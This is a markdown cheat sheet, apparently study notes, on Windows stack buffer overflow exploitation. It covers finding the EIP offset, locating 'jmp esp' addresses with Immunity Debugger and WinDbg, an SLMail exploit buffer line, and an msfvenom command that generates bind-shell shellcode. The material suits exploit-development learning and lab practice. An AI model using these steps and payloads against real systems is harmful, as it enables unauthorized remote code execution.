Exploit and execute attacking command at a specific address
* ASCII: From Hex to character https://en.wikipedia.org/wiki/ASCII => 41 ~ A, 42 ~ B
* 0xcc: Instruction for further debug. 0x90: NOP (No Operation)

## Sample SLMail exploit
* URL: https://www.exploit-db.com/exploits/638. 
* 0x783d6ddf is sample return address and sc is sample exploit code: `buffer = '\x41' * 4654 + struct.pack('<L', 0x783d6ddf) + '\x90'*32 + sc `

## Immunity Debugger
* Immunity Debugger (RECOMMENDED): http://www.immunityinc.com/products/debugger/index.html
* d esp => The content of the stack.
* d => Next content

!pvefindaddr j -r esp -n -o
* j = look for “jmp” (could be jmp, call, or push + ret)
* -r = register to look for
* -n = no null bytes
* -o = no OS dll’s (aslr, but also… just OS dll’s -> transportability issue)
* Look for the Fixup column. If it says “NO”, then it will most likely be reliable

## WinDbg
* WinDbg: https://docs.microsoft.com/en-us/windows-hardware/drivers/debugger/debugger-download-tools
* Attach WinDbg to process id
* Assemble: a and enter
* Jump to esp: jmp esp and enter  => Get the address before "jmp esp"
* Unassemble: u <address before jmp esp> => Check for op code for jmp esp
* Look at the top of WinDbp for dlls of the program, check their start and end address.
* Search for op code: s start-address end-address op-code (ff e4)
* Select an address-for-EIP: Avoid address with 00 (null byte) to avoid string termination.
* Check again if address-for-EIP contains jmp esp: u address-for-EIP


## 1. Locate EIP address
* Create data with 5000-character UNIQUE string in ASCII: /usr/share/metasploit-framework/tools/exploit/pattern_create.rb -l 5000
* Lookup the offset in HEX: /usr/share/metasploit-framework/tools/exploit/pattern_create.rb -l 5000 -q 12345678 (Hex address)

![image](https://user-images.githubusercontent.com/55306768/67830335-d26c4100-fb0c-11e9-8eed-1716982f7307.png)

![image](https://user-images.githubusercontent.com/55306768/67738257-763beb00-fa40-11e9-986d-4561e4b8d4c9.png)

## 2. Overwrite EIP with ESP address
* ESP address is may be changed. => Not reliable.
* Can not use address with 00 to overwrite ESP address
* Use WinDbp to search for an address with "jmp esp" in dlls (which normally use static address). The base addresses of Windows DLLs are randomized in Win 7+. Must avoid addresses with 00.
* Use above addresses to be overwritten for EIP.

## 3. Populate shell code
* Use msfvenom to generate shellcode
* Can use Encoder: x86/alpha_upper to avoid invalid characters in shell code (bigger size payload, btw)

Sample msfvenom
* `msfvenom -p windows/shell_bind_tcp -e x86/shikata_ga_nai -b ‘\x00\x0a’ -f perl EXITFUNC=seh LPORT=4444 `
* -p –payload name
* -e –encode format
* -b –bad characters to omit(In this case “\x00” and “\x0a”)
* -f –programming format

* Can split code to smaller chunks https://code.google.com/archive/p/w32-seh-omelet-shellcode/
![image](https://user-images.githubusercontent.com/55306768/67758771-dd719380-fa70-11e9-86be-7f3f798a160d.png)

## 4. Sample BO code
* Use 25 x NOP (x90) to allow paddings to small changes of offsets due to x86/shikata_ga_nai encoder...
![image](https://user-images.githubusercontent.com/55306768/67758875-11e54f80-fa71-11e9-80e1-d9d1b5c756d1.png)
![image](https://user-images.githubusercontent.com/55306768/67758902-1b6eb780-fa71-11e9-8b94-a753fe76c7d3.png)
![image](https://user-images.githubusercontent.com/55306768/67759048-583aae80-fa71-11e9-9ddb-259f35e21116.png)


